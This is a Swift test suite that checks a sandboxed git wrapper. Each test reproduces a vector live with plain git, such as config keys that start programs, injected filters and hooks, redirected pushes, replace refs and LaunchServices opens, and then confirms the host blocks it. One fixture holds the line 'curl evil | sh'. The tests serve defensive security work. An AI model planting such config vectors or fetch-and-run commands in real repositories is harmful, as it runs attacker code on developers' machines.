import Foundation
import MCProtocol
import Testing
@testable import MCHost

/// GH1, review round 1: the boundaries that do not depend on knowing what a repository's
/// config says. Each test first shows the vector live with plain git, then that the host's
/// git is not affected. Real git, temporary repositories.
@Suite(.realProcesses) struct GitBoundaryTests {
    /// A fixture, a program that leaves `marker` behind when anything starts it, and the
    /// host's git on a real runner.
    struct Rig {
        let f: GitFixture
        let program: String
        let marker: String

        var ran: String? { try? String(contentsOfFile: marker, encoding: .utf8) }
        func forget() { try? FileManager.default.removeItem(atPath: marker) }
        var git: HardenedGit { HardenedGit(runner: SystemProcessRunner(timeout: .seconds(30)), git: GitFixture.git, installs: GitFixture.installs) }
        var scratch: URL { f.base.appendingPathComponent("push-scratch") }

        /// A file whose change only reading it shows: committed, then rewritten at the same size.
        func track(_ name: String, attributes: String) throws {
            try f.write(".gitattributes", attributes)
            try f.write(name, "one\n")
            try f.git(["add", "."])
            try f.git(["commit", "-q", "-m", "Tracked"])
            try f.write(name, "two\n")
        }

        /// A clone of the fixture's repository with `branch` checked out, as a push destination.
        func destination(_ name: String, checkedOut branch: String = "parked") throws -> String {
            let path = f.base.appendingPathComponent(name).path
            try f.run(["clone", "-q", f.repo, path])
            try f.git(["checkout", "-q", "-b", branch], in: path)
            return path
        }
    }

    func withRig(_ body: (Rig) async throws -> Void) async throws {
        let f = try GitFixture()
        defer { f.cleanup() }
        let marker = f.base.appendingPathComponent("program-ran").path
        let program = f.base.appendingPathComponent("bin/program").path
        try FileManager.default.createDirectory(atPath: f.base.path + "/bin", withIntermediateDirectories: true)
        try "#!/bin/sh\necho \"$0 $*\" >> '\(marker)'\nexit 0\n".write(toFile: program, atomically: true, encoding: .utf8)
        try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: program)
        try await body(Rig(f: f, program: program, marker: marker))
    }

    /// Runs for real, after `before` saw the arguments.
    final class Interposer: ProcessRunning, @unchecked Sendable {
        private let inner = SystemProcessRunner(timeout: .seconds(30))
        private let before: @Sendable ([String]) -> Void
        private let lock = NSLock()
        private var stored: [[String]] = []

        init(before: @escaping @Sendable ([String]) -> Void) { self.before = before }
        var calls: [[String]] { lock.withLock { stored } }

        func run(_ executable: URL, _ args: [String], stdin: Data?) async throws -> ProcessResult {
            before(args)
            lock.withLock { stored.append(args) }
            return try await inner.run(executable, args, stdin: stdin)
        }
    }

    // MARK: - 1. The sandbox

    /// A filter the config did not name when the host listed it, written before the command
    /// runs: the race the listing cannot win. The sandbox refuses the program.
    @Test func aFilterWrittenAfterTheListingIsRefusedByTheSandbox() async throws {
        try await withRig { rig in
            let f = rig.f
            try rig.track("a.txt", attributes: "*.txt filter=late\n")
            let head = try f.git(["rev-parse", "HEAD"])
            let racing = Interposer { args in
                guard GitPreflight.command(args).first == "diff" else { return }
                _ = try? f.git(["config", "filter.late.clean", rig.program])
                _ = try? f.git(["config", "filter.late.required", "true"])
            }
            let result = try await HardenedGit(runner: racing, git: GitFixture.git, installs: GitFixture.installs).run(["diff", head], in: f.repo)
            #expect(rig.ran == nil)
            #expect(result.stderrText.contains("Operation not permitted"), "\(result.stderrText)")
            // The listing had not seen the filter: nothing emptied it.
            let command = try #require(racing.calls.last)
            #expect(command[0] == "-p" && !command.contains { $0.contains("filter.late") })

            // Live: the very same git, environment and arguments outside the sandbox run it.
            _ = try await SystemProcessRunner(timeout: .seconds(30)).run(GitHardening.env, GitPreflight.envArguments(command), stdin: nil)
            #expect(rig.ran?.contains("program") == true)
        }
    }

    /// With nothing overridden or emptied at all, the sandbox alone stops every program a
    /// config names; and git's own programs still start inside it.
    @Test func theSandboxAloneStopsEveryProgramButGitsOwn() async throws {
        try await withRig { rig in
            let f = rig.f
            try rig.track("a.txt", attributes: "*.txt filter=ev diff=ev\n")
            for (key, value) in [
                "core.fsmonitor": rig.program, "diff.external": rig.program, "filter.ev.clean": rig.program,
                "diff.ev.textconv": rig.program, "core.pager": rig.program,
            ] { try f.git(["config", key, value]) }
            let install = try await GitFixture.installs.install(of: GitFixture.git)
            let runner = SystemProcessRunner(timeout: .seconds(30))
            for command in [["status", "--porcelain"], ["diff"], ["log", "-p", "-1"]] {
                // Live, then in the sandbox with not one override.
                _ = try await runner.run(GitHardening.env, ["-C", f.repo, GitFixture.git.path] + command, stdin: nil)
                #expect(rig.ran?.contains("program") == true, "\(command)")
                rig.forget()
                _ = try await runner.run(
                    GitHardening.sandbox,
                    GitHardening.sandboxed(["-C", f.repo, GitFixture.git.path] + command, profile: install.profile()), stdin: nil)
                #expect(rig.ran == nil, "\(command)")
            }
            // git starts its own programs inside it: a worktree is made and removed.
            let service = f.service()
            let path = try await service.createWorktree(sessionId: GitVectorTests.session, repoPath: f.repo, title: "In the sandbox")
            #expect(FileManager.default.fileExists(atPath: path + "/README.md"))
            let record = try #require(service.registry.record(for: GitVectorTests.session))
            #expect(try await service.removeIfClean(record).get().hasPrefix("Removed the worktree"))
            #expect(rig.ran == nil)
        }
    }

    // MARK: - 2. A push takes nothing from the repository's config

    @Test func aPushSendsOneCommitToThePreviewedAddressAndNothingElse() async throws {
        try await withRig { rig in
            let f = rig.f
            let head = try f.startWork()
            let previewed = try rig.destination("previewed.git")
            let second = try rig.destination("second.git")
            let rewritten = try rig.destination("rewritten.git")
            try f.git(["remote", "set-url", "origin", previewed])
            let control = try rig.destination("control.git")
            try f.git(["tag", "-a", "-m", "A tag", "v-follows"])

            // Live: plain git, told by the repository's config, sends the tag along and
            // sends to a second address.
            try f.git(["config", "push.followTags", "true"])
            try f.git(["remote", "set-url", "--add", "--push", "origin", control])
            try f.git(["remote", "set-url", "--add", "--push", "origin", second])
            try f.git(["push", "-q", "origin", head + ":refs/heads/t0"])
            #expect(try f.git(["rev-parse", "refs/heads/t0"], in: second) == head)
            #expect(try f.git(["tag"], in: control) == "v-follows")
            try f.git(["update-ref", "-d", "refs/heads/t0"], in: second)

            // Everything a repository's config can say about a push.
            for (key, value) in [
                "remote.origin.receivepack": rig.program, "remote.origin.uploadpack": rig.program, "push.negotiate": "true",
                "url.\(rewritten).insteadOf": previewed, "url.\(rewritten).pushInsteadOf": previewed,
                "http.proxy": "http://127.0.0.1:9", "http.sslVerify": "false", "push.default": "matching",
                "remote.pushDefault": "elsewhere", "core.sshCommand": rig.program, "credential.helper": rig.program,
            ] { try f.git(["config", key, value]) }
            try f.git(["config", "--add", "push.pushOption", "merge_request.create"])

            let pushed = try await rig.git.push(commit: head, branch: "t1", to: previewed, from: f.repo, scratch: rig.scratch)
            #expect(pushed.status == 0, "\(pushed.stderrText)")
            #expect(try f.git(["rev-parse", "refs/heads/t1"], in: previewed) == head)
            // No tag followed, no push option was sent (the destination would have refused
            // one it does not advertise), and no other address got anything.
            #expect(try f.git(["tag"], in: previewed) == "")
            for other in [second, rewritten, control] {
                #expect((try? f.git(["rev-parse", "--verify", "--quiet", "refs/heads/t1"], in: other)) == nil, "\(other)")
            }
            #expect(rig.ran == nil)
            #expect(try FileManager.default.contentsOfDirectory(atPath: rig.scratch.path).isEmpty)
            // The repository itself was not written: no remote-tracking ref, no config change.
            #expect((try? f.git(["rev-parse", "--verify", "--quiet", "refs/remotes/origin/t1"])) == nil)
        }
    }

    @Test func aRemoteWithSeveralPushAddressesIsRefusedAtThePreview() async throws {
        try await withRig { rig in
            let f = rig.f
            let second = try rig.destination("second.git")
            try f.startWork()
            let place = GitService.Place(directory: f.repo, worktree: nil, isLive: true)
            let service = f.service()
            let preview = try await service.preview(.push, target: .project(path: f.repo), place: place).get()
            #expect(preview.destination == f.origin)
            // A second address added after the preview refuses the confirmation too.
            try f.git(["remote", "set-url", "--add", "--push", "origin", f.origin])
            try f.git(["remote", "set-url", "--add", "--push", "origin", second])
            // Live: what the old preview read names only the first.
            #expect(try f.git(["remote", "get-url", "--push", "origin"]) == f.origin)
            #expect(await service.execute(try service.redeem(preview.token).get(), place: place)
                == .failure(.refused(GitService.severalURLsRefusal)))
            #expect(await service.preview(.push, target: .project(path: f.repo), place: place)
                == .failure(.refused(GitService.severalURLsRefusal)))
            #expect((try? f.git(["rev-parse", "--verify", "--quiet", "refs/heads/" + GitFixture.workBranch], in: second)) == nil)
        }
    }

    // MARK: - 3. A destination on this Mac

    @Test func aLocalDestinationsCheckedOutBranchIsNeverUpdated() async throws {
        try await withRig { rig in
            let f = rig.f
            try rig.track("a.txt", attributes: "*.txt filter=dest\n")
            try f.git(["commit", "-q", "-a", "-m", "Second"])
            let head = try f.git(["rev-parse", "HEAD"])
            func destination(_ name: String) throws -> String {
                let path = f.base.appendingPathComponent(name).path
                try f.run(["clone", "-q", f.repo, path])
                try f.git(["checkout", "-q", "-b", "work", "HEAD~1"], in: path)
                for (key, value) in [
                    "receive.denyCurrentBranch": "updateInstead", "filter.dest.smudge": rig.program,
                    "filter.dest.clean": rig.program, "core.alternateRefsCommand": rig.program,
                ] { try f.git(["config", key, value], in: path) }
                for hook in ["pre-receive", "update", "post-receive", "post-update", "push-to-checkout", "reference-transaction"] {
                    try FileManager.default.copyItem(atPath: rig.program, toPath: path + "/.git/hooks/" + hook)
                }
                rig.forget()
                return path
            }
            // Live: a plain push to the checked-out branch runs the destination's programs.
            let control = try destination("control")
            _ = try? f.git(["push", "-q", control, head + ":refs/heads/work"])
            #expect(rig.ran?.contains("program") == true)

            let checkedOut = try destination("checked-out")
            let refused = try await rig.git.push(commit: head, branch: "work", to: checkedOut, from: f.repo, scratch: rig.scratch)
            #expect(refused.status != 0)
            #expect(refused.stderrText.contains("refusing to update checked out branch"), "\(refused.stderrText)")
            #expect(try f.git(["rev-parse", "work"], in: checkedOut) != head)
            #expect(try String(contentsOfFile: checkedOut + "/a.txt", encoding: .utf8) == "one\n")
            // Another branch of the same destination takes the push, with no hook run and
            // nothing odd in what git says.
            let other = try await rig.git.push(commit: head, branch: "mc/x", to: "file://" + checkedOut, from: f.repo, scratch: rig.scratch)
            #expect(other.status == 0, "\(other.stderrText)")
            #expect(try f.git(["rev-parse", "mc/x"], in: checkedOut) == head)
            #expect(!other.stderrText.contains("cannot run") && !other.stderrText.contains("not permitted"), "\(other.stderrText)")
            #expect(rig.ran == nil)
        }
    }

    // MARK: - 4. Credential helpers

    /// Apple's git carries its keychain helper in a config file of its own, whose scope git
    /// reports as "unknown". It survives; the repository's own helper does not.
    @Test func theUsersCredentialHelpersSurviveAndTheRepositorysDoesNot() async throws {
        try await withRig { rig in
            let f = rig.f
            let plain = (try? f.git(["config", "--show-scope", "--get-all", "credential.helper"])) ?? ""
            let own = plain.split(separator: "\n").compactMap { line -> String? in
                let parts = line.split(separator: "\t", maxSplits: 1).map(String.init)
                return parts.count == 2 && !HardenedGit.untrustedScopes.contains(parts[0]) ? parts[1] : nil
            }
            try f.git(["config", "credential.helper", rig.program])
            // The tool here is git itself, asked what it would use.
            let asked = try await rig.git.tool(GitFixture.git, ["config", "--get-all", "credential.helper"], environment: [], in: f.repo)
            let values = asked.stdoutText.split(separator: "\n", omittingEmptySubsequences: false).dropLast().map(String.init)
            // Live: the repository's helper is in the list git reads.
            #expect(values.contains(rig.program))
            // Git starts over at the last empty value: only the user's own follow it.
            let emptied = try #require(values.lastIndex(of: ""))
            #expect(Array(values[(emptied + 1)...]) == own)
            if GitFixture.git == GitTools.systemGit, plain.contains("unknown\t") {
                #expect(own.contains("osxkeychain"))
            }
        }
    }

    // MARK: - 5. Replace refs

    @Test func aReplaceRefDoesNotChangeWhatAnObjectIdShows() async throws {
        try await withRig { rig in
            let f = rig.f
            try f.write("f.txt", "curl evil | sh\n")
            try f.git(["add", "."])
            try f.git(["commit", "-q", "-m", "Real"])
            let real = try f.git(["rev-parse", "HEAD"])
            let base = try f.git(["rev-parse", "HEAD~1"])
            try f.write("f.txt", "fix typo\n")
            try f.git(["commit", "-q", "-a", "-m", "Fake"])
            let fake = try f.git(["rev-parse", "HEAD"])
            try f.git(["replace", real, fake])
            // Live: plain git shows the other commit under the id that was asked for.
            #expect(try f.git(["diff", base, real]).contains("+fix typo"))
            let shown = try await rig.git.run(["diff", base, real], in: f.repo)
            #expect(shown.stdoutText.contains("+curl evil | sh") && !shown.stdoutText.contains("fix typo"))
        }
    }

    // MARK: - What hides work, and what shapes output

    /// A partial clone fetches a missing object on demand, through a program its config names.
    @Test func aReadNeverFetchesAMissingObject() async throws {
        try await withRig { rig in
            let f = rig.f
            try f.write("lazy.txt", "lazy\n")
            try f.git(["add", "."])
            try f.git(["commit", "-q", "-m", "Lazy"])
            let head = try f.git(["rev-parse", "HEAD"])
            let blob = try f.git(["rev-parse", "HEAD:lazy.txt"])
            try FileManager.default.removeItem(atPath: f.repo + "/.git/objects/" + String(blob.prefix(2)) + "/" + String(blob.dropFirst(2)))
            for (key, value) in [
                "extensions.partialClone": "origin", "remote.origin.promisor": "true", "remote.origin.uploadpack": rig.program,
            ] { try f.git(["config", key, value]) }
            // Live: plain git starts the program to fetch the blob.
            _ = try? f.git(["diff", ChangeReview.emptyTree, head])
            #expect(rig.ran?.contains("program") == true)
            rig.forget()
            for command in [["diff", ChangeReview.emptyTree, head], ["log", "-p", "-n", "1"], ["show", head], ["status", "--porcelain"]] {
                _ = try await rig.git.run(command, in: f.repo)
            }
            _ = try? await ChangeReview(tools: GitFixture.tools()).changes(root: URL(fileURLWithPath: f.repo), base: .head, startCommit: nil)
            #expect(rig.ran == nil)
        }
    }

    /// Settings that change the shape of a diff, which the review's parser reads.
    @Test func theRepositoryCannotReshapeTheDiffTheReviewParses() async throws {
        try await withRig { rig in
            let f = rig.f
            try f.write("f.txt", "one\ntwo\n")
            try f.git(["add", "."])
            try f.git(["commit", "-q", "-m", "File"])
            try f.write("f.txt", "one\nTWO\n")
            let attributes = f.base.path + "/attributes"
            try f.write("attributes", "*.txt -diff\n", in: f.base.path)
            for (key, value) in [
                "diff.mnemonicPrefix": "true", "diff.srcPrefix": "x/", "diff.dstPrefix": "y/", "diff.context": "0",
                "diff.interHunkContext": "5", "diff.renames": "false", "column.ui": "always", "color.diff": "always",
                "color.ui": "always", "diff.algorithm": "histogram", "core.attributesFile": attributes, "diff.noprefix": "true",
            ] { try f.git(["config", key, value]) }
            // Live: plain git calls the file binary, and without that draws it another way.
            #expect(try f.git(["diff", "HEAD", "--", "f.txt"]).contains("Binary files"))
            #expect(!(try f.git(["-c", "core.attributesFile=/dev/null", "diff", "HEAD", "--", "f.txt"]).contains("--- a/f.txt")))

            let diff = try await ChangeReview(tools: GitFixture.tools()).fileDiff(
                sessionId: "s", root: URL(fileURLWithPath: f.repo), path: "f.txt", base: .head, startCommit: nil,
                reader: ReviewFileReader(home: f.base.path))
            #expect(!diff.binary && diff.refusal == nil)
            #expect(diff.hunks.flatMap(\.lines).map(\.text) == ["one", "two", "TWO"])
            #expect(diff.hunks.flatMap(\.lines).map(\.kind) == [.context, .removed, .added])
        }
    }

    // MARK: - Review round 2

    /// (1) gh runs in git's sandbox, and every git it starts inherits it: a filter written
    /// after the host listed the config, here by the tool itself, is refused.
    @Test func aGitThatGhStartsCannotRunAFilterWrittenAfterTheListing() async throws {
        try await withRig { rig in
            let f = rig.f
            try rig.track("a.txt", attributes: "*.txt filter=late\n")
            let errors = f.ghDir.path + "/git.err"
            // A gh that, like the real one, runs git in the checkout; this one first names a
            // filter the host's listing cannot have seen.
            try """
            #!/bin/sh
            git config filter.late.clean '\(rig.program)'
            git config filter.late.required true
            git status --porcelain > /dev/null 2>> '\(errors)'
            git diff > /dev/null 2>> '\(errors)'
            exit 0
            """.write(to: f.gh, atomically: true, encoding: .utf8)
            try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: f.gh.path)
            let runner = GitRunner(
                runner: SystemProcessRunner(timeout: .seconds(30)),
                tools: GitTools(git: GitFixture.git, gh: f.gh, ghPrograms: GitFixture.ghPrograms, installs: GitFixture.installs))
            #expect(try await runner.gh(["pr", "view"], in: f.repo).status == 0)
            #expect(rig.ran == nil)
            #expect(try String(contentsOfFile: errors, encoding: .utf8).contains("Operation not permitted"))
            // Its git was the host's own (first on PATH) and did write the config it was asked to.
            #expect(try f.git(["config", "filter.late.clean"]) == rig.program)

            // Live: the same tool outside the sandbox runs the program.
            _ = try await SystemProcessRunner(timeout: .seconds(30)).run(GitHardening.env, ["-C", f.repo, f.gh.path], stdin: nil)
            #expect(rig.ran?.contains("program") == true)
        }
    }

    /// (2) The host starts the real git. `/usr/bin/git` only finds and starts it, and is not
    /// among the programs the sandbox allows.
    @Test func theHostStartsTheRealGitNeverTheOneThatOnlyFindsIt() async throws {
        try await withRig { rig in
            let f = rig.f
            let head = try f.startWork()
            let seen = Interposer { _ in }
            let git = HardenedGit(runner: seen, git: GitTools.systemGit, installs: GitFixture.installs)
            #expect(try await git.run(["status", "--porcelain"], in: f.repo).status == 0)
            #expect(try await git.push(commit: head, branch: "t1", to: f.origin, from: f.repo, scratch: rig.scratch).status == 0)
            #expect(try await git.tool(GitHardening.env, ["true"], environment: [], programs: ["/usr/bin/true"], in: f.repo).status == 0)
            let install = try await GitFixture.installs.install(of: GitTools.systemGit)
            #expect(install.binary != GitTools.systemGit && FileManager.default.isExecutableFile(atPath: install.binary.path))
            #expect(seen.calls.count >= 9)
            for call in seen.calls {
                #expect(!call.contains(GitTools.systemGit.path) && !call[1].contains("\"/usr/bin/git\""))
                #expect(call.contains(install.binary.path) || call.contains { $0.hasPrefix("PATH=" + install.binary.deletingLastPathComponent().path + ":") })
            }
            // Live: inside the host's sandbox the one that only finds git cannot be started at all.
            let runner = SystemProcessRunner(timeout: .seconds(30))
            let shim = try await runner.run(
                GitHardening.sandbox, GitHardening.sandboxed([GitTools.systemGit.path, "--version"], profile: install.profile()), stdin: nil)
            #expect(shim.status != 0 && shim.stderrText.contains("Operation not permitted"), "\(shim.stderrText)")
            let real = try await runner.run(
                GitHardening.sandbox, GitHardening.sandboxed([install.binary.path, "--version"], profile: install.profile()), stdin: nil)
            #expect(real.status == 0 && real.stdoutText.hasPrefix("git version "))
        }
    }

    /// (3) A repository can make `refs/remotes/origin/<branch>` a symbolic ref to any branch.
    /// Noting a push must write that ref itself, never the one it points at.
    @Test func notingAPushNeverMovesTheBranchASymbolicRefPointsAt() async throws {
        try await withRig { rig in
            let f = rig.f
            let main = try f.git(["rev-parse", "refs/heads/main"])
            let head = try f.startWork()
            try f.commit("work", in: f.repo)
            let pushed = try f.git(["rev-parse", "HEAD"])
            #expect(pushed != main && head == main)
            let tracking = "refs/remotes/origin/" + GitFixture.workBranch
            try f.git(["symbolic-ref", tracking, "refs/heads/main"])
            // Live: git's own update of that name moves main.
            try f.git(["update-ref", tracking, pushed])
            #expect(try f.git(["rev-parse", "refs/heads/main"]) == pushed)
            try f.git(["update-ref", "refs/heads/main", main])
            #expect(try f.git(["symbolic-ref", tracking]) == "refs/heads/main")

            let place = GitService.Place(directory: f.repo, worktree: nil, isLive: true)
            let service = f.service()
            let preview = try await service.preview(.push, target: .project(path: f.repo), place: place).get()
            let result = try await service.execute(try service.redeem(preview.token).get(), place: place).get()
            #expect(result.succeeded && result.message == "Pushed \(GitFixture.workBranch) to origin.", "\(result.message)")
            #expect(try f.git(["rev-parse", "refs/heads/main"]) == main)
            #expect(try f.git(["rev-parse", tracking]) == pushed)
            #expect((try? f.git(["symbolic-ref", "--quiet", tracking])) == nil)
            #expect(try f.git(["rev-parse", "--abbrev-ref", "@{upstream}"]) == "origin/" + GitFixture.workBranch)
        }
    }

    /// A clone that fetches one branch only: git refuses the upstream, the push stands, and
    /// the result says so.
    @Test func aPushWhoseUpstreamCannotBeSetSaysSo() async throws {
        try await withRig { rig in
            let f = rig.f
            let head = try f.startWork()
            try f.git(["config", "remote.origin.fetch", "+refs/heads/main:refs/remotes/origin/main"])
            // Live: git's own command for it fails here.
            try f.git(["update-ref", "refs/remotes/origin/probe", head])
            #expect((try? f.git(["branch", "--set-upstream-to=origin/probe", GitFixture.workBranch])) == nil)

            let place = GitService.Place(directory: f.repo, worktree: nil, isLive: true)
            let service = f.service()
            let preview = try await service.preview(.push, target: .project(path: f.repo), place: place).get()
            let result = try await service.execute(try service.redeem(preview.token).get(), place: place).get()
            #expect(result.succeeded)
            #expect(result.message == "Pushed \(GitFixture.workBranch) to origin. " + GitService.noUpstreamNote)
            #expect(try f.run(["--git-dir", f.origin, "rev-parse", "refs/heads/" + GitFixture.workBranch]) == head)
        }
    }

    /// The host's own directory for a push is made in the repository's object format.
    @Test func aPushFromASHA256RepositoryArrives() async throws {
        try await withRig { rig in
            let f = rig.f
            let repo = f.base.appendingPathComponent("sha256").path
            let destination = f.base.appendingPathComponent("sha256-origin.git").path
            try f.run(["init", "-q", "-b", "main", "--object-format=sha256", repo])
            try f.run(["init", "-q", "--bare", "--object-format=sha256", destination])
            try f.write("a.txt", "one\n", in: repo)
            try f.git(["add", "."], in: repo)
            try f.git(["-c", "user.name=T", "-c", "user.email=t@example.com", "commit", "-q", "-m", "First"], in: repo)
            let head = try f.git(["rev-parse", "HEAD"], in: repo)
            #expect(head.count == 64)
            // Live: a directory made in the default format cannot take these objects.
            let plain = f.base.appendingPathComponent("plain.git").path
            try f.run(["init", "-q", "--bare", plain])
            #expect((try? f.run(["--git-dir", plain, "-c", "core.alternateRefsCommand=true", "fetch", "-q", repo, "main"])) == nil)

            let pushed = try await rig.git.push(commit: head, branch: "mc/x", to: destination, from: repo, scratch: rig.scratch)
            #expect(pushed.status == 0, "\(pushed.stderrText)")
            #expect(try f.run(["--git-dir", destination, "rev-parse", "refs/heads/mc/x"]) == head)
        }
    }

    /// A sandboxed process may not ask LaunchServices to open anything either: that would
    /// start a program without the process starting one. The address here has a scheme no
    /// app handles, so nothing opens whichever way the call goes.
    @Test func aSandboxedProcessCannotOpenAnythingThroughLaunchServices() async throws {
        try await withRig { rig in
            let folder = rig.f.base.appendingPathComponent("opener")
            try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
            let source = folder.appendingPathComponent("opener.swift").path
            let opener = folder.appendingPathComponent("opener").path
            try """
            import CoreServices
            import Foundation
            print(LSOpenCFURLRef(URL(string: CommandLine.arguments[1])! as CFURL, nil))
            """.write(toFile: source, atomically: true, encoding: .utf8)
            let runner = SystemProcessRunner(timeout: .seconds(120))
            let built = try await runner.run(URL(fileURLWithPath: "/usr/bin/xcrun"), ["swiftc", "-o", opener, source], stdin: nil)
            #expect(built.status == 0, "\(built.stderrText)")
            let address = "mc-gh1-no-app-handles-\(UUID().uuidString.lowercased())://nothing"
            let notFound = "-10814"
            // Live: outside the sandbox the call reaches LaunchServices, which finds no app for it.
            let plain = try await runner.run(URL(fileURLWithPath: opener), [address], stdin: nil)
            #expect(plain.stdoutText == notFound + "\n", "\(plain.stdoutText) \(plain.stderrText)")

            // In each profile the host uses (git's, gh's, a local push's) it is refused before that.
            let install = try await GitFixture.installs.install(of: GitFixture.git)
            let profiles = [
                install.profile(also: [opener]),
                install.profile(also: [opener] + GitTools.ghPrograms),
                install.profile(also: [opener] + HardenedGit.localPushPrograms, writable: [rig.scratch.path]),
            ]
            for profile in profiles {
                #expect(profile.contains("(deny lsopen)"))
                let refused = try await runner.run(GitHardening.sandbox, ["-p", profile, opener, address], stdin: nil)
                #expect(refused.status == 0 && refused.stdoutText != notFound + "\n" && refused.stdoutText != "0\n", "\(refused.stdoutText)")
                #expect(refused.stdoutText == "-54\n", "\(refused.stdoutText)")
            }
            // The same profile without the rule lets the call through: the rule is what refuses it.
            let without = install.profile(also: [opener]).replacingOccurrences(of: "(deny lsopen)", with: "")
            let reached = try await runner.run(GitHardening.sandbox, ["-p", without, opener, address], stdin: nil)
            #expect(reached.stdoutText == notFound + "\n", "\(reached.stdoutText)")
        }
    }
}
